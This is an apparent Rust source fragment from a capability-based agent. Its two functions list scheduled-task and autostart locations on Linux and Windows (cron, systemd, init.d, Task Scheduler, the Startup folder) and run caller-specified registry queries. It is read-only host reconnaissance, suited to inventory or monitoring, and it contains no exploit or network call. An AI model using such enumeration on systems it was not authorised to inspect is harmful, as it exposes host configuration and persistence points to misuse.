fn run_cron(_p: &Params) -> Result<CapResult, CapError> {
    let mut entries = Vec::new();
    #[cfg(windows)]
    let paths = ["C:\\Windows\\System32\\Tasks", "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\StartUp"];
    #[cfg(not(windows))]
    let paths = ["/etc/crontab", "/etc/cron.d", "/var/spool/cron", "/etc/systemd/system", "/etc/init.d"];
    for root in paths {
        let Ok(meta) = std::fs::metadata(root) else { continue };
        if !meta.is_dir() {
            entries.push(root.to_string());
            continue;
        }
        if let Ok(items) = std::fs::read_dir(root) {
            for (i, item) in items.flatten().enumerate() {
                if i >= 128 { break; }
                entries.push(format!("{}/{}", root.trim_end_matches(['/', '\\']), item.file_name().to_string_lossy()));
            }
        }
    }
    Ok(struct_result(json!({
        "os": if cfg!(windows) { "windows" } else { "linux" },
        "entries": entries, "count": entries.len()
    })))
}

fn run_reg(p: &Params) -> Result<CapResult, CapError> {
    let hive = p.string("hive", "HKLM")?;
    let path = p.string("path", "")?;
    let name = p.string("name", "")?;
    let out = platform::reg_query(hive.trim(), path.trim(), name.trim()).map_err(CapError::internal)?;
    Ok(struct_result(out))
}
